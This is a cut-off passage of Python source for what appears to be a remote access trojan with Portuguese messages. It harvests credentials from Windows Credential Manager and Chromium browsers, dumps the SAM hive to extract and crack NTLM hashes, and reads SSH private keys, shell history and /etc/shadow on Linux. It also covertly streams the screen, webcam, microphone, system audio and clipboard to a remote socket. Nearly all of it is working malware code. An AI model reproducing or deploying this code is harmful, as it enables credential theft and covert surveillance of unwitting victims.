        PPCREDENTIAL =ctypes .POINTER (PCREDENTIAL )

        advapi32 =ctypes .windll .advapi32 
        advapi32 .CredEnumerateW .argtypes =[
        ctypes .c_wchar_p ,ctypes .wintypes .DWORD ,
        ctypes .POINTER (ctypes .wintypes .DWORD ),
        ctypes .POINTER (PPCREDENTIAL )
        ]
        advapi32 .CredEnumerateW .restype =ctypes .wintypes .BOOL 
        advapi32 .CredFree .argtypes =[ctypes .c_void_p ]

        count =ctypes .wintypes .DWORD ()
        creds_ptr =PPCREDENTIAL ()

        ret =advapi32 .CredEnumerateW (
        None ,0 ,
        ctypes .byref (count ),
        ctypes .byref (creds_ptr )
        )

        if not ret :
            return "[-] Credential Manager: nenhuma credencial encontrada"

        results =[]
        type_map ={1 :"Generic",2 :"Domain",3 :"Certificate",4 :"DomainExt"}

        for i in range (count .value ):
            cred =creds_ptr [i ].contents 
            target =cred .TargetName or ""
            username =cred .UserName or ""
            cred_type =type_map .get (cred .Type ,str (cred .Type ))

            password =""
            if cred .CredentialBlobSize >0 and cred .CredentialBlob :
                try :
                    blob =bytes (bytearray (
                    cred .CredentialBlob [j ]&0xff 
                    for j in range (cred .CredentialBlobSize )
                    ))
                    password =blob .decode ('utf-16-le',errors ='ignore').rstrip ('\x00')
                except Exception :
                    password ="(binario)"

            if username or target :
                results .append (
                f"  [{cred_type :<10}] {target [:40 ]:<40} {username :<25} {password if password else '(vazio)'}"
                )

        advapi32 .CredFree (creds_ptr )

        if not results :
            return "[-] Credential Manager: nenhuma credencial com dados encontrada"

        header =f"  {'[TIPO]':<12} {'ALVO':<40} {'USUARIO':<25} {'SENHA'}"
        separator ="  "+"-"*95 
        output =[f"[+] Windows Credential Manager ({count .value } entradas):","",header ,separator ]
        output .extend (results )
        return "\n".join (output )

    except Exception as e :
        return f"[-] Credential Manager erro: {e }"

_COMMON_PASSWORDS =[
"","password","123456","12345678","1234","qwerty","12345","dragon",
"baseball","football","letmein","monkey","abc123","mustang","michael",
"shadow","master","jennifer","111111","2000","jordan","superman",
"harley","1234567","hunter","trustno1","ranger","buster","thomas",
"tigger","robert","soccer","batman","test","pass","killer","hockey",
"george","charlie","andrew","michelle","love","sunshine","jessica",
"pepper","daniel","access","123456789","654321","joshua","maggie",
"starwars","silver","william","dallas","yankees","123123","ashley",
"666666","hello","amanda","orange","biteme","freedom","computer",
"thunder","nicole","ginger","heather","hammer","summer","corvette",
"taylor","austin","1111","merlin","matthew","121212","golfer",
"cheese","princess","martin","chelsea","patrick","richard","diamond",
"yellow","secret","asdfgh","sparky","cowboy","camaro","matrix",
"falcon","iloveu","tennis","guitar","admin","welcome","password1",
"Password1","P@ssw0rd","Admin123","Welcome1","Senha123","senha",
"mudar123","trocar","admin123","root","toor","administrator",
"changeme","qwerty123","abc1234","password123","1q2w3e4r","iloveyou",
"monkey123","dragon123","Password","PASSWORD","Pa$$w0rd","p@ssword",
"Company1","Welcome123","letmein!","master123","login","passw0rd",
"hello123","charlie123","donald","password2","qwerty1","123qwe",
"zaq1zaq1","123321","1234qwer","a]b]c]1]2]3","p@ss","test123",
"guest","abc","1q2w3e","changeme123","welcome1","!@#$%^&*",
]

def _md4 (data ):
    """Pure Python MD4 (RFC 1320)"""
    M =0xFFFFFFFF 

    def F (x ,y ,z ):return (x &y )|((x ^M )&z )
    def G (x ,y ,z ):return (x &y )|(x &z )|(y &z )
    def H (x ,y ,z ):return x ^y ^z 
    def lrot (x ,n ):return ((x <<n )|(x >>(32 -n )))&M 

    msg =bytearray (data )
    msg_bits =len (data )*8 
    msg .append (0x80 )
    while len (msg )%64 !=56 :
        msg .append (0 )
    msg +=struct .pack ('<Q',msg_bits )

    a0 ,b0 ,c0 ,d0 =0x67452301 ,0xEFCDAB89 ,0x98BADCFE ,0x10325476 

    for i in range (0 ,len (msg ),64 ):
        X =list (struct .unpack ('<16I',bytes (msg [i :i +64 ])))
        a ,b ,c ,d =a0 ,b0 ,c0 ,d0 

        S1 =[3 ,7 ,11 ,19 ]
        for j in range (16 ):
            r =j %4 
            if r ==0 :a =lrot ((a +F (b ,c ,d )+X [j ])&M ,S1 [0 ])
            elif r ==1 :d =lrot ((d +F (a ,b ,c )+X [j ])&M ,S1 [1 ])
            elif r ==2 :c =lrot ((c +F (d ,a ,b )+X [j ])&M ,S1 [2 ])
            elif r ==3 :b =lrot ((b +F (c ,d ,a )+X [j ])&M ,S1 [3 ])

        S2 =[3 ,5 ,9 ,13 ]
        K2 =[0 ,4 ,8 ,12 ,1 ,5 ,9 ,13 ,2 ,6 ,10 ,14 ,3 ,7 ,11 ,15 ]
        for j in range (16 ):
            r ,k =j %4 ,K2 [j ]
            if r ==0 :a =lrot ((a +G (b ,c ,d )+X [k ]+0x5A827999 )&M ,S2 [0 ])
            elif r ==1 :d =lrot ((d +G (a ,b ,c )+X [k ]+0x5A827999 )&M ,S2 [1 ])
            elif r ==2 :c =lrot ((c +G (d ,a ,b )+X [k ]+0x5A827999 )&M ,S2 [2 ])
            elif r ==3 :b =lrot ((b +G (c ,d ,a )+X [k ]+0x5A827999 )&M ,S2 [3 ])

        S3 =[3 ,9 ,11 ,15 ]
        K3 =[0 ,8 ,4 ,12 ,2 ,10 ,6 ,14 ,1 ,9 ,5 ,13 ,3 ,11 ,7 ,15 ]
        for j in range (16 ):
            r ,k =j %4 ,K3 [j ]
            if r ==0 :a =lrot ((a +H (b ,c ,d )+X [k ]+0x6ED9EBA1 )&M ,S3 [0 ])
            elif r ==1 :d =lrot ((d +H (a ,b ,c )+X [k ]+0x6ED9EBA1 )&M ,S3 [1 ])
            elif r ==2 :c =lrot ((c +H (d ,a ,b )+X [k ]+0x6ED9EBA1 )&M ,S3 [2 ])
            elif r ==3 :b =lrot ((b +H (c ,d ,a )+X [k ]+0x6ED9EBA1 )&M ,S3 [3 ])

        a0 =(a0 +a )&M 
        b0 =(b0 +b )&M 
        c0 =(c0 +c )&M 
        d0 =(d0 +d )&M 

    return struct .pack ('<4I',a0 ,b0 ,c0 ,d0 )

def _compute_ntlm (password ):
    """NTLM hash = MD4(UTF-16-LE(password))"""
    pw =password .encode ('utf-16-le')
    try :
        return hashlib .new ('md4',pw ).digest ()
    except ValueError :
        return _md4 (pw )

def _str_to_key (s ):
    """Convert 7 bytes to 8-byte DES key with parity bits"""
    key =bytearray (8 )
    key [0 ]=s [0 ]>>1 
    key [1 ]=((s [0 ]&0x01 )<<6 )|(s [1 ]>>2 )
    key [2 ]=((s [1 ]&0x03 )<<5 )|(s [2 ]>>3 )
    key [3 ]=((s [2 ]&0x07 )<<4 )|(s [3 ]>>4 )
    key [4 ]=((s [3 ]&0x0F )<<3 )|(s [4 ]>>5 )
    key [5 ]=((s [4 ]&0x1F )<<2 )|(s [5 ]>>6 )
    key [6 ]=((s [5 ]&0x3F )<<1 )|(s [6 ]>>7 )
    key [7 ]=s [6 ]&0x7F 
    for i in range (8 ):
        key [i ]=(key [i ]<<1 )&0xFE 
    return bytes (key )

def _sid_to_key (rid ):
    """Generate two DES keys from a RID"""
    s1 =bytes ([
    rid &0xFF ,(rid >>8 )&0xFF ,(rid >>16 )&0xFF ,(rid >>24 )&0xFF ,
    rid &0xFF ,(rid >>8 )&0xFF ,(rid >>16 )&0xFF 
    ])
    s2 =bytes ([
    (rid >>24 )&0xFF ,rid &0xFF ,(rid >>8 )&0xFF ,(rid >>16 )&0xFF ,
    (rid >>24 )&0xFF ,rid &0xFF ,(rid >>8 )&0xFF 
    ])
    return _str_to_key (s1 ),_str_to_key (s2 )

def _des_ecb_decrypt (key_8 ,data ):
    """Single DES-ECB decrypt via TripleDES(K,K,K)"""
    from cryptography .hazmat .primitives .ciphers import Cipher ,algorithms ,modes 
    cipher =Cipher (algorithms .TripleDES (key_8 *3 ),modes .ECB ())
    dec =cipher .decryptor ()
    return dec .update (data )+dec .finalize ()

def _rc4_crypt (key ,data ):
    """RC4 encrypt/decrypt"""
    from cryptography .hazmat .primitives .ciphers import Cipher ,algorithms 
    cipher =Cipher (algorithms .ARC4 (key ),mode =None )
    return cipher .decryptor ().update (data )

def _aes_cbc_dec (key ,iv ,data ):
    """AES-CBC decrypt"""
    from cryptography .hazmat .primitives .ciphers import Cipher ,algorithms ,modes 
    cipher =Cipher (algorithms .AES (key ),modes .CBC (iv ))
    return cipher .decryptor ().update (data )

class _RegistryHive :
    """Minimal Windows registry hive file parser"""

    def __init__ (self ,filepath ):
        with open (filepath ,'rb')as f :
            self .data =f .read ()
        if self .data [:4 ]!=b'regf':
            raise ValueError ("Invalid registry hive")
        self .root_offset =struct .unpack_from ('<I',self .data ,0x24 )[0 ]

    def _abs (self ,offset ):
        return 0x1000 +offset 

    def _nk (self ,offset ):
        base =self ._abs (offset )+4 
        if self .data [base :base +2 ]!=b'nk':
            return None 
        name_len =struct .unpack_from ('<H',self .data ,base +0x48 )[0 ]
        return {
        'num_subkeys':struct .unpack_from ('<I',self .data ,base +0x14 )[0 ],
        'subkeys_off':struct .unpack_from ('<I',self .data ,base +0x1C )[0 ],
        'num_values':struct .unpack_from ('<I',self .data ,base +0x24 )[0 ],
        'values_off':struct .unpack_from ('<I',self .data ,base +0x28 )[0 ],
        'class_off':struct .unpack_from ('<I',self .data ,base +0x30 )[0 ],
        'class_size':struct .unpack_from ('<H',self .data ,base +0x4A )[0 ],
        'name':self .data [base +0x4C :base +0x4C +name_len ],
        }

    def _get_class (self ,nk ):
        if nk ['class_off']==0xFFFFFFFF or nk ['class_size']==0 :
            return b''
        base =self ._abs (nk ['class_off'])+4 
        return self .data [base :base +nk ['class_size']]

    def _enum_subkeys (self ,nk ):
        if nk ['num_subkeys']==0 :
            return []
        base =self ._abs (nk ['subkeys_off'])+4 
        sig =self .data [base :base +2 ]
        count =struct .unpack_from ('<H',self .data ,base +2 )[0 ]
        offsets =[]
        if sig in (b'lf',b'lh'):
            for i in range (count ):
                offsets .append (struct .unpack_from ('<I',self .data ,base +4 +i *8 )[0 ])
        elif sig ==b'li':
            for i in range (count ):
                offsets .append (struct .unpack_from ('<I',self .data ,base +4 +i *4 )[0 ])
        elif sig ==b'ri':
            for i in range (count ):
                sub_off =struct .unpack_from ('<I',self .data ,base +4 +i *4 )[0 ]
                sub_base =self ._abs (sub_off )+4 
                sub_sig =self .data [sub_base :sub_base +2 ]
                sub_count =struct .unpack_from ('<H',self .data ,sub_base +2 )[0 ]
                if sub_sig in (b'lf',b'lh'):
                    for j in range (sub_count ):
                        offsets .append (struct .unpack_from ('<I',self .data ,sub_base +4 +j *8 )[0 ])
                elif sub_sig ==b'li':
                    for j in range (sub_count ):
                        offsets .append (struct .unpack_from ('<I',self .data ,sub_base +4 +j *4 )[0 ])
        return offsets 

    def _get_value (self ,nk ,name ):
        if nk ['num_values']==0 :
            return None 
        vlist =self ._abs (nk ['values_off'])+4 
        target =name .encode ('ascii').upper ()if isinstance (name ,str )else name .upper ()
        for i in range (nk ['num_values']):
            vk_off =struct .unpack_from ('<I',self .data ,vlist +i *4 )[0 ]
            vk_base =self ._abs (vk_off )+4 
            if self .data [vk_base :vk_base +2 ]!=b'vk':
                continue 
            vname_len =struct .unpack_from ('<H',self .data ,vk_base +2 )[0 ]
            data_size =struct .unpack_from ('<I',self .data ,vk_base +4 )[0 ]
            data_off =struct .unpack_from ('<I',self .data ,vk_base +8 )[0 ]
            vname =self .data [vk_base +0x14 :vk_base +0x14 +vname_len ]
            if vname .upper ()!=target :
                continue 
            is_resident =(data_size &0x80000000 )!=0 
            actual_size =data_size &0x7FFFFFFF 
            if is_resident and actual_size <=4 :
                return struct .pack ('<I',data_off )[:actual_size ]
            else :
                d_base =self ._abs (data_off )+4 
                return self .data [d_base :d_base +actual_size ]
        return None 

    def find_key (self ,path ):
        parts =path .strip ('\\').split ('\\')
        current =self ._nk (self .root_offset )
        if not current :
            return None 
        for part in parts :
            found =False 
            for off in self ._enum_subkeys (current ):
                sub =self ._nk (off )
                if not sub :
                    continue 
                try :
                    sname =sub ['name'].decode ('ascii')
                except Exception :
                    sname =sub ['name'].decode ('utf-16-le',errors ='ignore')
                if sname .upper ()==part .upper ():
                    current =sub 
                    found =True 
                    break 
            if not found :
                return None 
        return current 

    def enum_subkeys (self ,nk ):
        result =[]
        for off in self ._enum_subkeys (nk ):
            sub =self ._nk (off )
            if sub :
                try :
                    name =sub ['name'].decode ('ascii')
                except Exception :
                    name =sub ['name'].decode ('utf-16-le',errors ='ignore')
                result .append ((name ,sub ))
        return result 

def _get_boot_key (system_path ):
    """Extract boot key from SYSTEM hive"""
    hive =_RegistryHive (system_path )

    select_key =hive .find_key ('Select')
    if not select_key :
        return None 
    current =hive ._get_value (select_key ,'Current')
    if not current :
        return None 

    cs_num =struct .unpack ('<I',current )[0 ]
    lsa_key =hive .find_key (f'ControlSet{cs_num :03d}\\Control\\Lsa')
    if not lsa_key :
        return None 

    boot_raw =b''
    for key_name in ['JD','Skew1','GBG','Data']:
        for name ,nk in hive .enum_subkeys (lsa_key ):
            if name .upper ()==key_name .upper ():
                boot_raw +=hive ._get_class (nk )
                break 

    hex_str =boot_raw .decode ('utf-16-le')
    scrambled =bytes .fromhex (hex_str )
    P =[8 ,5 ,4 ,2 ,11 ,9 ,13 ,3 ,0 ,6 ,1 ,12 ,14 ,10 ,15 ,7 ]
    return bytes ([scrambled [i ]for i in P ])

def _decrypt_sam_key (f_value ,boot_key ):
    """Decrypt SAM key from F value using boot key"""
    revision =struct .unpack_from ('<I',f_value ,0x68 )[0 ]

    if revision ==1 :
        salt =f_value [0x70 :0x80 ]
        encrypted =f_value [0x80 :0xA0 ]
        rc4_key =hashlib .md5 (
        salt 
        +b"!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%\0"
        +boot_key 
        +b"0123456789012345678901234567890123456789\0"
        ).digest ()
        return _rc4_crypt (rc4_key ,encrypted )[:16 ]

    elif revision in (2 ,3 ):
        iv =f_value [0x78 :0x88 ]
        encrypted =f_value [0x88 :0xA8 ]
        return _aes_cbc_dec (boot_key ,iv ,encrypted )[:16 ]

    return None 

def _decrypt_nt_hash (nt_data ,rid ,sam_key ):
    """Decrypt individual NT hash from V value data"""
    if len (nt_data )<4 :
        return None 

    revision =struct .unpack_from ('<H',nt_data ,2 )[0 ]

    if revision ==1 :
        if len (nt_data )<20 :
            return None 
        rc4_key =hashlib .md5 (
        sam_key +struct .pack ('<I',rid )+b"NTPASSWORD\0"
        ).digest ()
        obfuscated =_rc4_crypt (rc4_key ,nt_data [4 :20 ])

    elif revision ==2 :
        if len (nt_data )<40 :
            return None 
        iv =nt_data [8 :24 ]
        enc =nt_data [24 :24 +32 ]
        obfuscated =_aes_cbc_dec (sam_key ,iv ,enc )[:16 ]

    else :
        return None 

    key1 ,key2 =_sid_to_key (rid )
    return _des_ecb_decrypt (key1 ,obfuscated [:8 ])+_des_ecb_decrypt (key2 ,obfuscated [8 :16 ])

def _extract_sam_hashes (sam_path ,system_path ):
    """Extract NTLM hashes from SAM/SYSTEM hive files"""
    boot_key =_get_boot_key (system_path )
    if not boot_key :
        return None ,"[-] Falha ao extrair boot key do SYSTEM hive"

    sam_hive =_RegistryHive (sam_path )

    account_key =sam_hive .find_key ('SAM\\Domains\\Account')
    if not account_key :
        return None ,"[-] Chave SAM\\Domains\\Account nao encontrada"

    f_value =sam_hive ._get_value (account_key ,'F')
    if not f_value :
        return None ,"[-] Valor F nao encontrado no SAM"

    sam_key =_decrypt_sam_key (f_value ,boot_key )
    if not sam_key :
        return None ,"[-] Falha ao descriptografar SAM key"

    users_key =sam_hive .find_key ('SAM\\Domains\\Account\\Users')
    if not users_key :
        return None ,"[-] Chave Users nao encontrada"

    EMPTY_NT ="31d6cfe0d16ae931b73c59d7e0c089c0"
    results ={}

    for name ,nk in sam_hive .enum_subkeys (users_key ):
        if name .upper ()=='NAMES':
            continue 
        try :
            rid =int (name ,16 )
        except ValueError :
            continue 

        v_value =sam_hive ._get_value (nk ,'V')
        if not v_value :
            continue 

        name_off =struct .unpack_from ('<I',v_value ,0x0C )[0 ]+0xCC 
        name_len =struct .unpack_from ('<I',v_value ,0x10 )[0 ]
        username =v_value [name_off :name_off +name_len ].decode ('utf-16-le',errors ='ignore')

        nt_off =struct .unpack_from ('<I',v_value ,0xA8 )[0 ]+0xCC 
        nt_len =struct .unpack_from ('<I',v_value ,0xAC )[0 ]

        if nt_len ==0 :
            results [username ]={'rid':rid ,'hash':EMPTY_NT ,'empty':True }
            continue 

        nt_data =v_value [nt_off :nt_off +nt_len ]
        nt_hash =_decrypt_nt_hash (nt_data ,rid ,sam_key )

        if nt_hash :
            h =nt_hash .hex ()
            results [username ]={'rid':rid ,'hash':h ,'empty':h ==EMPTY_NT }
        else :
            results [username ]={'rid':rid ,'hash':'(falha na descriptografia)','empty':False }

    return results ,None 

def _crack_ntlm (hashes_dict ):
    """Dictionary attack on extracted NTLM hashes"""
    cracked ={}
    precomputed ={}

    usernames =list (hashes_dict .keys ())
    extra =[]
    for u in usernames :
        extra .extend ([u ,u .lower (),u .upper (),u +"1",u +"123",u +"!",u +"@123"])

    wordlist =_COMMON_PASSWORDS +extra 

    for pw in wordlist :
        if pw not in precomputed :
            precomputed [pw ]=_compute_ntlm (pw ).hex ()

    for username ,info in hashes_dict .items ():
        if info ['empty']:
            cracked [username ]="(sem senha)"
            continue 

        target =info ['hash']
        if target .startswith ('('):
            continue 

        for pw ,h in precomputed .items ():
            if h ==target :
                cracked [username ]=pw 
                break 

    return cracked 

def _dump_sam_hashes ():
    if not IS_WINDOWS :
        return "[-] SAM Dump: so disponivel no Windows"

    try :
        import ctypes 
        is_admin =ctypes .windll .shell32 .IsUserAnAdmin ()

        if not is_admin :
            return "[-] SAM Dump: requer privilegios de administrador (execute como admin)"

        import tempfile 
        tmp_dir =tempfile .mkdtemp ()
        sam_path =os .path .join (tmp_dir ,'sam.save')
        system_path =os .path .join (tmp_dir ,'system.save')

        r1 =subprocess .run (
        ['reg','save','HKLM\\SAM',sam_path ,'/y'],
        capture_output =True ,timeout =15 
        )
        r2 =subprocess .run (
        ['reg','save','HKLM\\SYSTEM',system_path ,'/y'],
        capture_output =True ,timeout =15 
        )

        if r1 .returncode !=0 or r2 .returncode !=0 :
            return "[-] SAM Dump: falha ao salvar hives do registro"

        hashes ,error =_extract_sam_hashes (sam_path ,system_path )

        try :
            os .remove (sam_path )
            os .remove (system_path )
            os .rmdir (tmp_dir )
        except Exception :
            pass 

        if error :
            return error 

        if not hashes :
            return "[-] SAM Dump: nenhuma conta encontrada"

        output =["[+] SAM Hashes Extraidos:",""]
        header =f"  {'USUARIO':<25} {'RID':<8} {'NTLM HASH':<35} {'SENHA'}"
        output .append (header )
        output .append ("  "+"-"*90 )

        cracked =_crack_ntlm (hashes )

        for username ,info in hashes .items ():
            rid =info ['rid']
            h =info ['hash']
            pw =cracked .get (username ,"(nao crackeada)")
            output .append (f"  {username :<25} {rid :<8} {h :<35} {pw }")

        total =len (hashes )
        found =len (cracked )
        output .append ("")
        output .append (f"[+] {found }/{total } senhas descobertas")

        not_cracked ={u :i for u ,i in hashes .items ()if u not in cracked }
        if not_cracked :
            output .append ("")
            output .append ("[!] Para as nao crackeadas, use hashcat offline:")
            output .append ("    hashcat -m 1000 hashes.txt wordlist.txt")

        return "\n".join (output )

    except Exception as e :
        return f"[-] SAM Dump erro: {e }"

def _harvest_linux_creds ():
    if IS_WINDOWS :
        return "[-] Linux creds: nao aplicavel no Windows"

    results =[]
    home =Path .home ()

    for hist_file in [".bash_history",".zsh_history",".fish_history"]:
        p =home /hist_file 
        if p .exists ():
            try :
                content =p .read_text (errors ='ignore')
                snippet =content [-3000 :]
                results .append (f"[+] {hist_file } (ultimas entradas):\n{snippet }")
            except Exception :
                pass 

    ssh_dir =home /".ssh"
    if ssh_dir .exists ():
        for key_file in ssh_dir .iterdir ():
            if "pub"not in key_file .name and key_file .is_file ():
                try :
                    results .append (f"[+] SSH key privada ({key_file .name }):\n{key_file .read_text ()}")
                except Exception :
                    pass 

    for cred_file in ["/etc/passwd","/etc/shadow"]:
        p =Path (cred_file )
        if p .exists ():
            try :
                results .append (f"[+] {cred_file }:\n{p .read_text ()}")
            except PermissionError :
                results .append (f"[-] {cred_file }: sem permissao de leitura")
            except Exception :
                pass 

    for env_file in [home /".env",home /".netrc",home /".pgpass"]:
        if env_file .exists ():
            try :
                results .append (f"[+] {env_file .name }:\n{env_file .read_text ()}")
            except Exception :
                pass 

    return "\n\n".join (results )if results else "[-] Nenhuma credencial Linux encontrada"

def harvest_credentials ():
    results =[]

    results .append (_harvest_wifi_creds ())

    if not IS_WINDOWS :
        results .append (_harvest_linux_creds ())

    if IS_WINDOWS :
        results .append (_harvest_credential_manager ())

        browsers ={
        "Chrome":os .path .join (os .getenv ('LOCALAPPDATA',''),'Google','Chrome','User Data'),
        "Edge":os .path .join (os .getenv ('LOCALAPPDATA',''),'Microsoft','Edge','User Data'),
        "Brave":os .path .join (os .getenv ('LOCALAPPDATA',''),'BraveSoftware','Brave-Browser','User Data'),
        "Opera":os .path .join (os .getenv ('APPDATA',''),'Opera Software','Opera Stable'),
        }

        for name ,path in browsers .items ():
            if os .path .exists (path ):
                results .append (_harvest_chromium_creds (name ,path ))
            else :
                results .append (f"[-] {name }: nao instalado")

        results .append (_dump_sam_hashes ())

    return "\n\n".join (results )

def take_screenshot ():
    try :
        import mss 

        with mss .mss ()as sct :
            monitor =sct .monitors [0 ]
            screenshot =sct .grab (monitor )

            from PIL import Image 
            img =Image .frombytes ("RGB",screenshot .size ,screenshot .bgra ,"raw","BGRX")

            buffer =BytesIO ()
            img .save (buffer ,format ="PNG",optimize =True )
            png_data =buffer .getvalue ()
            buffer .close ()

            return {
            'success':True ,
            'data':base64 .b64encode (png_data ).decode ('utf-8'),
            'size':len (png_data )
            }

    except ImportError :
        return {
        'success':False ,
        'error':'mss ou Pillow nao instalado (pip install mss Pillow)'
        }
    except Exception as e :
        return {
        'success':False ,
        'error':str (e )
        }

def _find_loopback_device ():
    if not IS_WINDOWS :
        return None

    try :
        import pyaudiowpatch as _paw
        p =_paw .PyAudio ()
        try :
            wasapi =p .get_host_api_info_by_type (_paw .paWASAPI )
            default_out =p .get_device_info_by_index (wasapi ['defaultOutputDevice'])
            loopback_dev =None
            for lb in p .get_loopback_device_info_generator ():
                if default_out ['name']in lb ['name']:
                    loopback_dev =lb
                    break
            if loopback_dev is None :
                try :
                    loopback_dev =next (p .get_loopback_device_info_generator ())
                except StopIteration :
                    pass
            if loopback_dev :
                return {
                'index':int (loopback_dev ['index']),
                'rate':int (loopback_dev ['defaultSampleRate']),
                'channels':min (int (loopback_dev ['maxInputChannels']),2 ),
                'backend':'pyaudiowpatch'
                }
        finally :
            p .terminate ()
    except Exception :
        pass

    try :
        import sounddevice as sd
        hostapis =sd .query_hostapis ()
        for api in hostapis :
            if 'wasapi'not in api ['name'].lower ():
                continue
            out =api .get ('default_output_device',-1 )
            if out <0 :
                for di in api .get ('devices',[]):
                    try :
                        d =sd .query_devices (di )
                        if d ['max_output_channels']>0 :
                            out =di
                            break
                    except Exception :
                        continue
            if out >=0 :
                dev =sd .query_devices (out )
                return {
                'index':out ,
                'rate':int (dev ['default_samplerate']),
                'channels':min (dev ['max_output_channels'],2 ),
                'backend':'sounddevice'
                }
    except Exception :
        pass

    return None

def _stream_system_audio (c ,loopback_info ,stop_event ,send_lock ):
    backend =loopback_info .get ('backend','sounddevice')
    CHUNK =4096
    if backend =='pyaudiowpatch':
        try :
            import pyaudiowpatch as _paw
            p =_paw .PyAudio ()
            stream =p .open (
            format =_paw .paInt16 ,
            channels =loopback_info ['channels'],
            rate =loopback_info ['rate'],
            frames_per_buffer =CHUNK ,
            input =True ,
            input_device_index =loopback_info ['index']
            )
            try :
                while not stop_event .is_set ():
                    pcm =stream .read (CHUNK ,exception_on_overflow =False )
                    with send_lock :
                        c .send (b'A'+pcm )
            finally :
                stream .stop_stream ()
                stream .close ()
                p .terminate ()
        except Exception :
            pass
    else :
        try :
            import sounddevice as sd
            from queue import Queue ,Empty
            audio_queue =Queue ()

            def audio_callback (indata ,frames ,time_info ,status ):
                audio_queue .put (bytes (indata ))

            stream =sd .RawInputStream (
            device =loopback_info ['index'],
            samplerate =loopback_info ['rate'],
            channels =loopback_info ['channels'],
            dtype ='int16',
            blocksize =CHUNK ,
            callback =audio_callback ,
            extra_settings =sd .WasapiSettings (loopback =True ,auto_convert =True )
            )
            stream .start ()
            while not stop_event .is_set ():
                while not audio_queue .empty ():
                    try :
                        pcm =audio_queue .get_nowait ()
                        with send_lock :
                            c .send (b'A'+pcm )
                    except Empty :
                        break
                sleep (0.01 )
            stream .stop ()
            stream .close ()
        except Exception :
            pass

def start_mic_stream (c ):
    global mic_streaming 
    try :
        import sounddevice as sd 
    except ImportError :
        c .send (b"[-] sounddevice nao instalado (pip install sounddevice)\n\n")
        return 

    devices =sd .query_devices ()
    mic_index =None 
    for i ,dev in enumerate (devices ):
        if dev ['max_input_channels']>0 :
            name =dev ['name'].lower ()
            if not any (x in name for x in ['stereo mix','loopback','what u hear','wave out','mixagem']):
                mic_index =i 
                break 

    if mic_index is None :
        c .send (b"[-] Nenhum microfone conectado no dispositivo\n\n")
        return 

    mic_streaming =True 
    RATE =16000 
    CHANNELS =1 
    CHUNK =4096 

    c .send (f"[MIC_READY]{RATE }|{CHANNELS }[/MIC_READY]".encode ())

    try :
        stream =sd .InputStream (
        device =mic_index ,
        samplerate =RATE ,
        channels =CHANNELS ,
        dtype ='int16',
        blocksize =CHUNK 
        )
        stream .start ()

        while mic_streaming :
            c .settimeout (0.05 )
            try :
                stop_cmd =c .recv (1024 ).decode ().strip ()
                if stop_cmd =="/mic stop":
                    break 
            except socket .timeout :
                pass 

            data ,overflowed =stream .read (CHUNK )
            audio_b64 =base64 .b64encode (data .tobytes ()).decode ('utf-8')
            c .send (f"[MIC_FRAME]{audio_b64 }[/MIC_FRAME]".encode ())

        stream .stop ()
        stream .close ()
    except Exception as e :
        c .send (f"[-] Mic erro: {e }\n\n".encode ())
    finally :
        mic_streaming =False 
        c .send (b"[MIC_STOP]")

def start_clipboard_monitor (c ):
    global clipboard_monitoring 

    if not IS_WINDOWS :
        c .send (b"[-] Clipboard monitor: so disponivel no Windows\n\n")
        return 

    clipboard_monitoring =True 
    c .send (b"[+] Clipboard monitor ativado\n\n")

    last_content =""

    try :
        while clipboard_monitoring :
            try :
                ctypes .windll .user32 .OpenClipboard (0 )
                try :
                    if ctypes .windll .user32 .IsClipboardFormatAvailable (1 ):
                        handle =ctypes .windll .user32 .GetClipboardData (1 )
                        if handle :
                            ctypes .windll .kernel32 .GlobalLock .restype =ctypes .c_char_p 
                            data =ctypes .windll .kernel32 .GlobalLock (handle )
                            if data :
                                text =data .decode ('utf-8',errors ='ignore')
                                ctypes .windll .kernel32 .GlobalUnlock (handle )
                                if text !=last_content and text .strip ():
                                    last_content =text 
                                    timestamp =datetime .now ().strftime ("%H:%M:%S")
                                    c .send (f"[CLIP][{timestamp }] {text [:500 ]}[/CLIP]".encode ())
                finally :
                    ctypes .windll .user32 .CloseClipboard ()
            except Exception :
                pass 
            sleep (1 )
    except Exception :
        pass 
    finally :
        clipboard_monitoring =False 

def stop_clipboard_monitor ():
    global clipboard_monitoring 
    clipboard_monitoring =False 

def capture_webcam (c ):
    try :
        import cv2 
    except ImportError :
        c .send (b"[-] opencv nao instalado (pip install opencv-python)\n\n")
        return 

    try :
        cap =cv2 .VideoCapture (0 )
        if not cap .isOpened ():
            c .send (b"[-] Nenhuma webcam detectada\n\n")
            return 

        sleep (0.5 )
        ret ,frame =cap .read ()
        cap .release ()

        if not ret :
            c .send (b"[-] Falha ao capturar frame da webcam\n\n")
            return 

        _ ,buf =cv2 .imencode ('.jpg',frame ,[cv2 .IMWRITE_JPEG_QUALITY ,70 ])
        jpg_data =buf .tobytes ()
        img_b64 =base64 .b64encode (jpg_data ).decode ('utf-8')

        c .send (f"[+] Webcam capturada ({len (jpg_data )} bytes)\n[FILE_START]\n".encode ())
        c .send (img_b64 .encode ())
        c .send (b"\n[FILE_END]\n\n")

    except Exception as e :
        c .send (f"[-] Webcam erro: {e }\n\n".encode ())

def stream_webcam (c ):
    try :
        import cv2 
    except ImportError :
        c .send (b"[-] opencv nao instalado (pip install opencv-python)\n\n")
        return 

    try :
        cap =cv2 .VideoCapture (0 )
        if not cap .isOpened ():
            c .send (b"[-] Nenhuma webcam detectada\n\n")
            return 

        c .send (b"[WEBCAM_READY]")

        while True :
            c .settimeout (0.05 )
            try :
                stop_cmd =c .recv (1024 ).decode ().strip ()
                if stop_cmd =="/webcam stop":
                    break 
            except socket .timeout :
                pass 

            ret ,frame =cap .read ()
            if not ret :
                break 

            frame =cv2 .resize (frame ,(frame .shape [1 ]//2 ,frame .shape [0 ]//2 ))
            _ ,buf =cv2 .imencode ('.jpg',frame ,[cv2 .IMWRITE_JPEG_QUALITY ,35 ])
            frame_b64 =base64 .b64encode (buf .tobytes ()).decode ('utf-8')
            c .send (f"[WCFRAME]{frame_b64 }[/WCFRAME]".encode ())
            sleep (0.1 )

        cap .release ()
    except Exception as e :
        c .send (f"[-] Webcam stream erro: {e }\n\n".encode ())
    finally :
        c .send (b"[WEBCAM_STOP]")

def _harvest_chromium_cookies (browser_name ,user_data_path ):
    import sqlite3 
    import tempfile 

    results =[]

    local_state_path =os .path .join (user_data_path ,'Local State')
    if not os .path .exists (local_state_path ):
        return f"[-] {browser_name } Cookies: Local State nao encontrado"

    key =_get_chromium_key (local_state_path )
    if not key :
        return f"[-] {browser_name } Cookies: Falha ao extrair chave"

    cookie_paths =[]
    try :
        for item in os .listdir (user_data_path ):
